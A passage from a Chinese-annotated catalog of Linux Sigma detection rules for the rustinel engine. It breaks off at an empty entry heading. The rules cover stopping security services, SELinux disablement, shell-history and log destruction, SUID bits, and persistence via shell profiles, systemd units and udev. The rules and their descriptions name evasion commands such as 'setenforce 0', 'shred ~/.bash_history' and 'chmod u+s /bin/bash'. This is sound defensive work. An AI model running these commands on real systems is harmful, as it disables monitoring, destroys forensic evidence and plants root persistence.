检测用 systemctl 停止、禁用或 mask Linux 安全服务（auditd、apparmor，以及常见 EDR agent），或用 `setenforce 0` 关掉 SELinux 强制。这是 TeamTNT 风格云主机和挖矿入侵的第一步。服务列表就是调优面，对应 Windows 那条「停掉安全服务」的规则。

### 使用场景

- 场景：入侵开头先关掉审计、强制访问控制或 EDR。
- 命中条件：systemctl 停止/禁用/mask 名单内服务，或 `setenforce 0`。
- 调优：名单外的安全产品要自己加。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_stop_security_services.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Security Service Stop (auditd / AppArmor / SELinux / EDR)
id: 0cb59840-b420-4332-b7d1-2c3d4343901f
status: experimental
description: >
  Detects stopping, disabling or masking of a Linux security service via
  systemctl (auditd, apparmor, and common EDR agents), or disabling SELinux
  enforcement via setenforce 0. This is the first move of TeamTNT-style cloud and
  cryptomining intrusions. The service list is the tuning surface, mirroring the
  Windows security-service-stop rule.
references:
  - https://attack.mitre.org/techniques/T1562/001/
author: rustinel-rules
date: 2026-07-09
tags:
  - attack.defense-evasion
  - attack.t1562.001
logsource:
  category: process_creation
  product: linux
detection:
  selection_systemctl:
    Image|endswith: '/systemctl'
    CommandLine|contains:
      - 'stop'
      - 'disable'
      - 'mask'
  systemctl_service:
    CommandLine|contains:
      - 'auditd'
      - 'apparmor'
      - 'falcon-sensor'
      - 'falcon'
      - 'mdatp'
      - 'sysmon'
      - 'osqueryd'
      - 'wazuh'
  selection_setenforce:
    Image|endswith: '/setenforce'
    CommandLine|contains:
      - ' 0'
      - 'Permissive'
  condition: (selection_systemctl and systemctl_service) or selection_setenforce
falsepositives:
  - Administrator maintenance windows; the service list is the tuning surface.
level: medium
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "systemctl_service"
      guidance: "The service list is the tuning surface; add or remove agents to match your estate."
    - surface: "ParentImage"
      guidance: "Exclude orchestrators and maintenance tooling that stop agents during approved windows."
  negatives:
    - reason: "checking the status of a security service"
      fields:
        Image: "/usr/bin/systemctl"
        CommandLine: "systemctl status auditd"
    - reason: "starting a security service"
      fields:
        Image: "/usr/bin/systemctl"
        CommandLine: "systemctl start auditd"
    - reason: "stopping an unrelated service"
      fields:
        Image: "/usr/bin/systemctl"
        CommandLine: "systemctl stop nginx"
    - reason: "setting SELinux to enforcing"
      fields:
        Image: "/usr/sbin/setenforce"
        CommandLine: "setenforce 1"
```

## 21. Shell History Destroyed in Place

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.003 |

### 页面原文

Detects a history file being emptied or overwritten in place rather than deleted - `shred ~/.bash_history`, `truncate -s 0 ~/.zsh_history`, `cat /dev/null > ~/.bash_history`, or symlinking the history file at /dev/null so nothing is ever written again. None of these produce a delete or a rename, and the resulting write is indistinguishable from a normal shell saving its history, so the command line is the only place this behaviour is visible. Companion to the delete (6df6fcdc-e5e5-413b-aabe-ec3d51d6bfeb) and rename (55e6e499-c8d5-4d12-8e03-dd56f113d2a0) rules. Known gap: the history file has to appear literally on the command line, so indirection through a variable (`truncate -s 0 "$HISTFILE"`) is not matched.

### 说明

检测历史文件被原地清空或覆盖，而不是被删除。例子包括 `shred ~/.bash_history`、`truncate -s 0 ~/.zsh_history`、`cat /dev/null > ~/.bash_history`，以及把历史文件符号链接到 `/dev/null`，让以后什么都写不进去。这些动作不产生删除，也不产生重命名；写出来的内容同 shell 正常保存历史无法区分，所以只有命令行能看见。它配套删除规则 `6df6fcdc-e5e5-413b-aabe-ec3d51d6bfeb` 和重命名规则 `55e6e499-c8d5-4d12-8e03-dd56f113d2a0`。已知缺口：历史文件名必须字面出现在命令行上，经变量间接引用（`truncate -s 0 "$HISTFILE"`）不匹配。

### 使用场景

- 场景：清掉 shell 历史，但不删除文件。
- 命中条件：命令行字面包含历史文件，并且是 shred、truncate、重定向清空或链到 `/dev/null`。
- 不覆盖：`truncate -s 0 "$HISTFILE"` 这类变量间接引用。文件事件本身区分不出这和正常保存历史。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_history_destruction.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Shell History Destroyed in Place
id: d16b52ef-8048-4edd-aafc-50a5a5c3c889
status: experimental
description: >
  Detects a history file being emptied or overwritten in place rather than
  deleted — `shred ~/.bash_history`, `truncate -s 0 ~/.zsh_history`,
  `cat /dev/null > ~/.bash_history`, or symlinking the history file at
  /dev/null so nothing is ever written again.
  None of these produce a delete or a rename, and the resulting write is
  indistinguishable from a normal shell saving its history, so the command line
  is the only place this behaviour is visible. Companion to the delete
  (6df6fcdc-e5e5-413b-aabe-ec3d51d6bfeb) and rename
  (55e6e499-c8d5-4d12-8e03-dd56f113d2a0) rules.
  Known gap: the history file has to appear literally on the command line, so
  indirection through a variable (`truncate -s 0 "$HISTFILE"`) is not matched.
references:
  - https://attack.mitre.org/techniques/T1070/003/
author: rustinel-rules
date: 2026-09-12
tags:
  - attack.defense-evasion
  - attack.t1070.003
logsource:
  category: process_creation
  product: linux
detection:
  selection_history:
    CommandLine|contains:
      - '.bash_history'
      - '.zsh_history'
      - '.sh_history'
      - '.ash_history'
      - '.ksh_history'
  selection_shred:
    Image|endswith:
      - '/shred'
  selection_truncate_img:
    Image|endswith:
      - '/truncate'
  selection_truncate_flag:
    CommandLine|contains:
      - ' -s 0'
      - ' -s0'
      - ' --size=0'
  selection_devnull_img:
    Image|endswith:
      - '/ln'
      - '/cp'
      - '/dd'
      - '/install'
      - '/bash'
      - '/sh'
      - '/dash'
      - '/zsh'
      - '/ksh'
  selection_devnull_arg:
    CommandLine|contains:
      - '/dev/null'
  condition: selection_history and (selection_shred or (selection_truncate_img and selection_truncate_flag) or (selection_devnull_img and selection_devnull_arg))
falsepositives:
  - Hardening or privacy scripts that clear history as a deliberate policy step.
  - Container image builds that blank history files during cleanup.
level: medium
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: low
  test_status: atomic
  tuning:
    - surface: "ParentImage"
      guidance: "Exclude hardening or privacy scripts and image-build steps that clear history on purpose."
    - surface: "CommandLine"
      guidance: "The rule needs the history file name plus a destroying verb; reading tools (less, cat, grep) never match."
  negatives:
    - reason: "reading the history file"
      fields:
        Image: "/usr/bin/less"
        CommandLine: "less /home/alice/.bash_history"
    - reason: "searching the history file"
      fields:
        Image: "/usr/bin/grep"
        CommandLine: "grep ssh /home/alice/.bash_history"
    - reason: "truncating history to a non-zero size"
      fields:
        Image: "/usr/bin/truncate"
        CommandLine: "truncate -s 1M /home/alice/.bash_history"
    - reason: "shredding an unrelated file"
      fields:
        Image: "/usr/bin/shred"
        CommandLine: "shred -u /home/alice/notes.txt"
    - reason: "linking /dev/null to a non-history path"
      fields:
        Image: "/usr/bin/ln"
        CommandLine: "ln -sf /dev/null /home/alice/.cache/x"
```

## 22. Shell History File Deleted

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.003 |

### 页面原文

Detects deletion of a shell history file (.bash_history, .zsh_history and friends) - an almost-universal attacker hygiene step and a cheap post-compromise tripwire. This rule is deliberately scoped to `file_delete`. Rustinel reports an O_APPEND/O_TRUNC open as a Modify on the generic `file_event` channel, which every interactive shell produces when it saves history on exit, so a `file_event` rule on the same filenames fires on normal shell use and says nothing about tampering. A delete is not a member of `file_event`, which is why the previous shape of this rule could never see the behaviour it named. Companion rules cover the two other ways a history file goes away without a delete: renaming it out of place (55e6e499-c8d5-4d12-8e03-dd56f113d2a0) and destroying its contents in place (d16b52ef-8048-4edd-aafc-50a5a5c3c889).

### 说明

检测删除 shell 历史文件（`.bash_history`、`.zsh_history` 一类）。这几乎是攻击者都会做的卫生步骤，也是便宜的失陷后绊线。规则故意限定在 `file_delete`。Rustinel 把 `O_APPEND` / `O_TRUNC` 打开报成通用 `file_event` 上的 Modify，每个交互式 shell 退出保存历史都会产生，所以同一批文件名上的 `file_event` 规则会在正常使用时响，说明不了篡改。删除不是 `file_event` 的成员，这就是这条规则以前的写法永远看不见它所要抓的行为的原因。另外两种不经删除让历史消失的方式，由配套规则覆盖：移走（`55e6e499-c8d5-4d12-8e03-dd56f113d2a0`）和原地摧毁内容（`d16b52ef-8048-4edd-aafc-50a5a5c3c889`）。

### 使用场景

- 场景：删除 shell 历史文件，作为失陷后的绊线。
- 命中条件：`file_delete` 删除 `.bash_history`、`.zsh_history` 一类文件。
- 不要改挂到 `file_event`：shell 正常退出保存历史就是 Modify，会在日常使用时响，而且仍然看不见删除。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_delete_lnx_history_delete.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Shell History File Deleted
id: 6df6fcdc-e5e5-413b-aabe-ec3d51d6bfeb
status: experimental
description: >
  Detects deletion of a shell history file (.bash_history, .zsh_history and
  friends) — an almost-universal attacker hygiene step and a cheap
  post-compromise tripwire.
  This rule is deliberately scoped to `file_delete`. Rustinel reports an
  O_APPEND/O_TRUNC open as a Modify on the generic `file_event` channel, which
  every interactive shell produces when it saves history on exit, so a
  `file_event` rule on the same filenames fires on normal shell use and says
  nothing about tampering. A delete is not a member of `file_event`, which is why
  the previous shape of this rule could never see the behaviour it named.
  Companion rules cover the two other ways a history file goes away without a
  delete: renaming it out of place (55e6e499-c8d5-4d12-8e03-dd56f113d2a0) and
  destroying its contents in place (d16b52ef-8048-4edd-aafc-50a5a5c3c889).
references:
  - https://attack.mitre.org/techniques/T1070/003/
author: rustinel-rules
date: 2026-07-09
modified: 2026-09-12
tags:
  - attack.defense-evasion
  - attack.t1070.003
logsource:
  category: file_delete
  product: linux
detection:
  selection:
    TargetFilename|endswith:
      - '.bash_history'
      - '.zsh_history'
      - '.sh_history'
      - '.ash_history'
      - '.ksh_history'
      - '/.history'
  condition: selection
falsepositives:
  - Dotfile managers and provisioning tools that replace a home directory wholesale.
  - Container image builds that strip history files as a cleanup step.
level: medium
rustinel:
  telemetry:
    - file_delete
  expected_false_positive_level: low
  test_status: atomic
  tuning:
    - surface: "Image"
      guidance: "Exclude dotfile managers and provisioning tools that replace a home directory wholesale."
    - surface: "TargetFilename"
      guidance: "Build containers delete history as cleanup; scope the rule to interactive hosts."
  negatives:
    - reason: "a history backup that is not a shell history file"
      fields:
        Image: "/usr/bin/rm"
        TargetFilename: "/home/alice/.bash_history.bak"
    - reason: "deleting an unrelated dotfile"
      fields:
        Image: "/usr/bin/rm"
        TargetFilename: "/home/alice/.viminfo"
    - reason: "deleting an ordinary file"
      fields:
        Image: "/usr/bin/rm"
        TargetFilename: "/tmp/build.log"
```

## 23. Shell History File Renamed Away

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.003 |

### 页面原文

Detects a shell history file being renamed out of place - `mv ~/.bash_history /tmp/x`, or moving it aside before dropping a sanitized replacement. Matching is on `SourceFilename`, the pre-rename name, so this fires only when a history file is the thing being moved. The direction matters: zsh with HIST_SAVE_BY_COPY (the default) saves history by writing a temporary file and renaming it *onto* .zsh_history on every shell exit. That rename has a temporary as its source, so it does not match here - which is exactly the normal-use case the previous `file_event` rule alerted on.

### 说明

检测 shell 历史文件被移走，例如 `mv ~/.bash_history /tmp/x`，或先挪开再放一个洗过的替代文件。匹配字段是 `SourceFilename`，也就是重命名之前的名字，所以只有「被移动的那个文件是历史文件」才会响。方向重要：zsh 默认 `HIST_SAVE_BY_COPY`，每次 shell 退出都是先写临时文件，再重命名到 `.zsh_history` 上。那次重命名的源是临时文件，这里不匹配。这正是以前的 `file_event` 规则对正常使用告警的情况。

### 使用场景

- 场景：把历史文件挪走，或换上一份洗过的历史。
- 命中条件：重命名的源文件名是历史文件（`SourceFilename`）。
- 不覆盖：zsh 正常退出时「临时文件改名为 `.zsh_history`」。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_rename_lnx_history_rename_away.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Shell History File Renamed Away
id: 55e6e499-c8d5-4d12-8e03-dd56f113d2a0
status: experimental
description: >
  Detects a shell history file being renamed out of place — `mv ~/.bash_history
  /tmp/x`, or moving it aside before dropping a sanitized replacement. Matching is
  on `SourceFilename`, the pre-rename name, so this fires only when a history file
  is the thing being moved.
  The direction matters: zsh with HIST_SAVE_BY_COPY (the default) saves history by
  writing a temporary file and renaming it *onto* .zsh_history on every shell exit.
  That rename has a temporary as its source, so it does not match here — which is
  exactly the normal-use case the previous `file_event` rule alerted on.
references:
  - https://attack.mitre.org/techniques/T1070/003/
author: rustinel-rules
date: 2026-09-12
tags:
  - attack.defense-evasion
  - attack.t1070.003
logsource:
  category: file_rename
  product: linux
detection:
  selection:
    SourceFilename|endswith:
      - '.bash_history'
      - '.zsh_history'
      - '.sh_history'
      - '.ash_history'
      - '.ksh_history'
      - '/.history'
  condition: selection
falsepositives:
  - Backup or dotfile tooling that rotates history files by renaming them.
level: medium
rustinel:
  telemetry:
    - file_rename
  expected_false_positive_level: low
  test_status: atomic
  tuning:
    - surface: "Image"
      guidance: "Exclude backup and dotfile tooling that rotates history files by renaming them."
    - surface: "SourceFilename"
      guidance: "Shells that rewrite history (zsh) rename a temp file onto the history file; only the source side is matched, so that stays quiet."
  negatives:
    - reason: "zsh renaming its temp file onto the history file"
      fields:
        Image: "/usr/bin/zsh"
        SourceFilename: "/home/alice/.zsh_history.new"
        TargetFilename: "/home/alice/.zsh_history"
    - reason: "renaming an unrelated dotfile"
      fields:
        Image: "/usr/bin/mv"
        SourceFilename: "/home/alice/.bashrc"
        TargetFilename: "/home/alice/.bashrc.old"
    - reason: "renaming an ordinary file"
      fields:
        Image: "/usr/bin/mv"
        SourceFilename: "/tmp/a.txt"
        TargetFilename: "/tmp/b.txt"
```

## 24. Shell Profile / RC File Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1546.004 |

### 页面原文

Detects creation or replacement of shell initialization files (user rc files, /etc/profile.d drop-ins) used to execute attacker code at shell startup. Moderately noisy due to legitimate dotfile management, so intended for the Advanced tier.

### 说明

检测创建或替换 shell 初始化文件，包括用户 rc 和 `/etc/profile.d` 的 drop-in，用来在 shell 启动时执行攻击者的代码。合法的 dotfile 管理会带来中等噪声，所以打算放在 Advanced 层。

### 使用场景

- 场景：改 shell 启动文件，让下次开 shell 就执行代码。
- 命中条件：创建或替换用户 rc，或 `/etc/profile.d` 下的文件。
- 噪声：正常人管 dotfile 也会写这些路径。原文定为 Advanced。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_shell_profile_persistence.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Shell Profile / RC File Persistence
id: 5f607182-93a4-45b6-9fc7-4a5b6c7d8e95
status: experimental
description: >
  Detects creation or replacement of shell initialization files (user rc files,
  /etc/profile.d drop-ins) used to execute attacker code at shell startup.
  Moderately noisy due to legitimate dotfile management, so intended for the
  Advanced tier.
references:
  - https://github.com/Karib0u/rustinel/issues/686
  - https://attack.mitre.org/techniques/T1546/004/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-02
tags:
  - attack.persistence
  - attack.privilege-escalation
  - attack.t1546.004
logsource:
  category: file_event
  product: linux
detection:
  selection_user_rc:
    TargetFilename|endswith:
      - '/.bashrc'
      - '/.bash_profile'
      - '/.bash_login'
      - '/.profile'
      - '/.zshrc'
      - '/.zprofile'
  selection_system:
    TargetFilename|contains: '/etc/profile.d/'
  selection_system_files:
    TargetFilename|endswith:
      - '/etc/bash.bashrc'
      - '/etc/profile'
  filter_container_unpack:
    Image|re: '^/usr/(local/)?s?bin/(containerd|dockerd)$'
    TargetFilename|startswith:
      - '/var/lib/containerd/'
      - '/var/lib/docker/'
  condition: (selection_user_rc or selection_system or selection_system_files) and not filter_container_unpack
falsepositives:
  - Image unpacking under custom runtime storage paths or by other runtimes.
  - Dotfile management, provisioning, and developer environment setup.
level: medium
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "Image"
      guidance: "Exclude dotfile managers, provisioning tools and package managers that write profile files."
    - surface: "TargetFilename"
      guidance: "Developer workstations edit .bashrc and .zshrc constantly; scope user rc files to servers, or alert only on /etc/profile.d and system files there."
    - surface: "filter_container_unpack"
      guidance: "Extend the startswith list when container runtimes use a custom storage root."
  negatives:
    - reason: "containerd unpacking an image layer that ships /root/.bashrc"
      fields:
        Image: "/usr/bin/containerd"
        TargetFilename: "/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/12/fs/root/.bashrc"
    - reason: "dockerd extracting a layer under its storage root"
      fields:
        Image: "/usr/bin/dockerd"
        TargetFilename: "/var/lib/docker/overlay2/ab12/diff/etc/profile"
    - reason: "shell history, not a startup file"
      fields:
        Image: "/usr/bin/bash"
        TargetFilename: "/home/alice/.bash_history"
    - reason: "a profile backup that is never sourced"
      fields:
        Image: "/usr/bin/cp"
        TargetFilename: "/home/alice/.bashrc.bak"
```

## 25. SUID/SGID Bit Added via chmod

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1548.001 |

### 页面原文

Detects chmod setting the setuid or setgid bit, a standard privilege-escalation persistence step after initial access (for example chmod u+s /bin/bash to keep a root-capable shell).

### 说明

检测 `chmod` 设置 setuid 或 setgid 位。这是初始访问之后标准的提权持久化步骤，例如 `chmod u+s /bin/bash`，留下一个能够变成 root 的 shell。

### 使用场景

- 场景：制造一个带 SUID/SGID 的二进制，为后续提权或持久化做准备。
- 命中条件：`chmod` 设置 setuid 或 setgid。
- 关系：这是「经 SUID 以 root 跑起来的 shell」那条的创建侧。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_chmod_suid.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: SUID/SGID Bit Added via chmod
id: 7a34ffc3-adbc-4d9d-94a4-4bd33ac05cc3
status: experimental
description: >
  Detects chmod setting the setuid or setgid bit, a standard privilege-escalation
  persistence step after initial access (for example chmod u+s /bin/bash to keep
  a root-capable shell).
references:
  - https://attack.mitre.org/techniques/T1548/001/
author: rustinel-rules
date: 2026-07-09
modified: 2026-10-08
tags:
  - attack.privilege-escalation
  - attack.persistence
  - attack.t1548.001
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    Image|endswith: '/chmod'
    # The mode is chmod's first non-option argument, so a file that merely
    # looks like a mode (`chmod 644 4755`) or a later argument does not match.
    CommandLine|re:
      # Symbolic: +s, u+s, g+s, a+s, ug+xs, u=rwxs, a-x,u+s, ...
      - '(^|[\s/])chmod\s+(-\S+\s+)*(\S*,)?[ugoa]*[+=][rwxXt]*s[rwxXst]*(,\S*)?(\s|$)'
      # Octal with a setuid or setgid bit: 2xxx, 4xxx, 6xxx (sticky combos
      # 3xxx, 5xxx, 7xxx included), optionally zero-prefixed.
      - '(^|[\s/])chmod\s+(-\S+\s+)*0?[2-7][0-7]{3}(\s|$)'
  filter_pkg:
    ParentImage|re: '^/(usr/)?s?bin/(dpkg|rpm)$'
  condition: selection and not filter_pkg
falsepositives:
  - Package post-install scripts occasionally set setuid bits; the package-manager
    parent filter handles the bulk (best-effort parent field on Linux).
level: medium
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "filter_pkg"
      guidance: "Extend ParentImage with other package tooling in use (dnf, yum, apt, apk, pacman)."
    - surface: "CommandLine"
      guidance: "Allowlist known-good setuid helpers (a full path) that your configuration management sets."
  negatives:
    - reason: "dpkg post-install script restoring a setuid helper"
      fields:
        Image: "/usr/bin/chmod"
        CommandLine: "chmod 4755 /usr/bin/sudo"
        ParentImage: "/usr/bin/dpkg"
    - reason: "ordinary executable bit"
      fields:
        Image: "/usr/bin/chmod"
        CommandLine: "chmod u+x deploy.sh"
    - reason: "plain permissive mode without a special bit"
      fields:
        Image: "/usr/bin/chmod"
        CommandLine: "chmod 755 /usr/local/bin/tool"
    - reason: "sticky bit only"
      fields:
        Image: "/usr/bin/chmod"
        CommandLine: "chmod 1777 /tmp/shared"
```

## 26. System Log Clearing (journal and /var/log)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.002 |

### 页面原文

Detects clearing of system logs - vacuuming the systemd journal, or removing / truncating / shredding files under /var/log. A standard step in cryptominer and botnet installs to erase evidence of the intrusion.

### 说明

检测清除系统日志：对 systemd journal 做 vacuum，或删除、截断、粉碎 `/var/log` 下的文件。挖矿程序和僵尸网络安装里，这是抹掉入侵痕迹的标准步骤。

### 使用场景

- 场景：挖矿或僵尸网络安装后清日志。
- 命中条件：journal vacuum，或对 `/var/log` 做删除、截断、粉碎。
- 原文没有写排除 logrotate。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_log_clear.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: System Log Clearing (journal and /var/log)
id: 6b124b53-1d4b-48a2-86b7-4df9bf43de61
status: experimental
description: >
  Detects clearing of system logs — vacuuming the systemd journal, or removing /
  truncating / shredding files under /var/log. A standard step in cryptominer and
  botnet installs to erase evidence of the intrusion.
references:
  - https://attack.mitre.org/techniques/T1070/002/
author: rustinel-rules
date: 2026-07-09
tags:
  - attack.defense-evasion
  - attack.t1070.002
logsource:
  category: process_creation
  product: linux
detection:
  selection_journal:
    Image|endswith: '/journalctl'
    CommandLine|contains: '--vacuum'
  selection_varlog:
    Image|endswith:
      - '/rm'
      - '/truncate'
      - '/shred'
    CommandLine|contains: '/var/log'
  condition: selection_journal or selection_varlog
falsepositives:
  - Disk-space cleanup jobs that vacuum journals; filter known cron parent images.
level: medium
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "ParentImage"
      guidance: "Exclude disk-space cleanup jobs (logrotate wrappers, cron) that vacuum journals."
    - surface: "CommandLine"
      guidance: "Scope the /var/log branch to rm/truncate/shred of live logs; allowlist rotation paths your jobs use."
  negatives:
    - reason: "reading the journal"
      fields:
        Image: "/usr/bin/journalctl"
        CommandLine: "journalctl --since today -u ssh"
    - reason: "reading a log file"
      fields:
        Image: "/usr/bin/tail"
        CommandLine: "tail -f /var/log/syslog"
    - reason: "deleting a temp file outside /var/log"
      fields:
        Image: "/usr/bin/rm"
        CommandLine: "rm -f /tmp/build.log"
    - reason: "truncating an application file outside /var/log"
      fields:
        Image: "/usr/bin/truncate"
        CommandLine: "truncate -s 0 /srv/app/app.log"
```

## 27. Systemd Unit Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1543.002 |

### 页面原文

Detects creation of a systemd service, timer or socket unit in a system or per-user unit directory, a durable persistence mechanism. Noisy on hosts where packages are installed/updated, so intended for the Advanced tier with tuning.

### 说明

检测在系统单元目录或每用户单元目录里创建 systemd 的 service、timer 或 socket 单元。这是能留住的持久化。经常安装或更新软件包的主机会很吵，所以打算放在 Advanced 层并做调优。

### 使用场景

- 场景：用 systemd 服务、定时器或 socket 做持久化。
- 命中条件：在系统或用户单元目录创建这三类单元文件。
- 噪声：装包、升级会写单元。原文定为 Advanced。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_systemd_persistence.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Systemd Unit Persistence
id: 3d4e5f60-7182-4394-9da5-2e3f4a5b6c73
status: experimental
description: >
  Detects creation of a systemd service, timer or socket unit in a system or
  per-user unit directory, a durable persistence mechanism. Noisy on hosts where
  packages are installed/updated, so intended for the Advanced tier with tuning.
references:
  - https://github.com/Karib0u/rustinel/issues/686
  - https://attack.mitre.org/techniques/T1543/002/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-02
tags:
  - attack.persistence
  - attack.privilege-escalation
  - attack.t1543.002
logsource:
  category: file_event
  product: linux
detection:
  selection_path:
    TargetFilename|contains:
      - '/etc/systemd/system/'
      - '/lib/systemd/system/'
      - '/usr/lib/systemd/system/'
      - '/.config/systemd/user/'
  selection_ext:
    TargetFilename|endswith:
      - '.service'
      - '.timer'
      - '.socket'
  filter_container_unpack:
    Image|re: '^/usr/(local/)?s?bin/(containerd|dockerd)$'
    TargetFilename|startswith:
      - '/var/lib/containerd/'
      - '/var/lib/docker/'
  condition: (selection_path and selection_ext) and not filter_container_unpack
falsepositives:
  - Image unpacking under custom runtime storage paths or by other runtimes.
  - Package installation and updates that ship systemd units.
level: medium
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "Image"
      guidance: "Exclude approved configuration-management agents (ansible, puppet, chef, salt) that deploy units on a schedule."
    - surface: "TargetFilename"
      guidance: "Package managers write units constantly; scope to hosts where unit changes are unexpected, or filter on the unit name of known-good software."
    - surface: "filter_container_unpack"
      guidance: "Extend the startswith list when containerd or dockerd use a custom storage root."
  negatives:
    - reason: "containerd unpacking an image layer that ships a unit file"
      fields:
        Image: "/usr/bin/containerd"
        TargetFilename: "/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/12/fs/etc/systemd/system/app.service"
    - reason: "dockerd extracting a layer under its storage root"
      fields:
        Image: "/usr/bin/dockerd"
        TargetFilename: "/var/lib/docker/overlay2/ab12/diff/etc/systemd/system/web.service"
    - reason: "a unit-looking file outside every systemd directory"
      fields:
        Image: "/usr/bin/vim"
        TargetFilename: "/home/alice/notes/backup.service"
    - reason: "a non-unit file inside a systemd directory"
      fields:
        Image: "/usr/bin/vim"
        TargetFilename: "/etc/systemd/system/README.txt"
```

## 28. udev Rules Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1547 |

### 页面原文

Detects creation or modification of a udev rules file, a persistence mechanism that can run an attacker binary on device events. udev is the notable gap in Linux persistence coverage (cron, systemd, ld.so.preload, ssh keys and shell profiles are already covered) and is actively used by recent Linux malware such as sedexp.

### 说明

检测创建或修改 udev 规则文件。这种持久化可以在设备事件发生时运行攻击者的二进制。udev 是 Linux 持久化覆盖里明显还空着的一块：cron、systemd、`ld.so.preload`、SSH 密钥和 shell profile 已经有规则。近期 Linux 恶意软件如 sedexp 在实际使用它。

### 使用场景

- 场景：写 udev 规则，在设备事件时启动攻击者二进制。
- 命中条件：udev 规则文件被创建或修改。
- 原文点名的样本家族是 sedexp。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_udev_persistence.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: udev Rules Persistence
id: 1bb5e9e4-f17e-476e-8e77-aaa1858f12f7
status: experimental
description: >
  Detects creation or modification of a udev rules file, a persistence mechanism
  that can run an attacker binary on device events. udev is the notable gap in
  Linux persistence coverage (cron, systemd, ld.so.preload, ssh keys and shell
  profiles are already covered) and is actively used by recent Linux malware such
  as sedexp.
references:
  - https://attack.mitre.org/techniques/T1547/
author: rustinel-rules
date: 2026-07-09
tags:
  - attack.persistence
  - attack.privilege-escalation
  - attack.t1547
logsource:
  category: file_event
  product: linux
detection:
  selection:
    TargetFilename|startswith:
      - '/etc/udev/rules.d/'
      - '/lib/udev/rules.d/'
      - '/usr/lib/udev/rules.d/'
  filter_pkg:
    Image|re: '^/(usr/)?s?bin/(dpkg|rpm|dnf|apt|apt-get|yum)$'
  condition: selection and not filter_pkg
falsepositives:
  - Driver and package installs write udev rules; the package-manager image filter
    handles the bulk.
level: medium
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "filter_pkg"
      guidance: "Add other package tooling (pacman, apk, zypper) or driver installers your fleet uses."
    - surface: "Image"
      guidance: "Exclude configuration-management agents that ship udev rules for known hardware."
  negatives:
    - reason: "dpkg installing a driver rule"
      fields:
        Image: "/usr/bin/dpkg"
        TargetFilename: "/lib/udev/rules.d/70-uaccess.rules"
    - reason: "apt-get installing a rule"
      fields:
        Image: "/usr/bin/apt-get"
        TargetFilename: "/etc/udev/rules.d/90-vendor.rules"
    - reason: "hwdb data, not a rule"
      fields:
        Image: "/usr/bin/vim"
        TargetFilename: "/etc/udev/hwdb.d/60-custom.hwdb"
```

## 29. Execution from World-Writable / Temporary Directory (Hunting)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Low（低） |
| 平台 | Linux |
| ATT&CK | T1059.004 |

### 页面原文

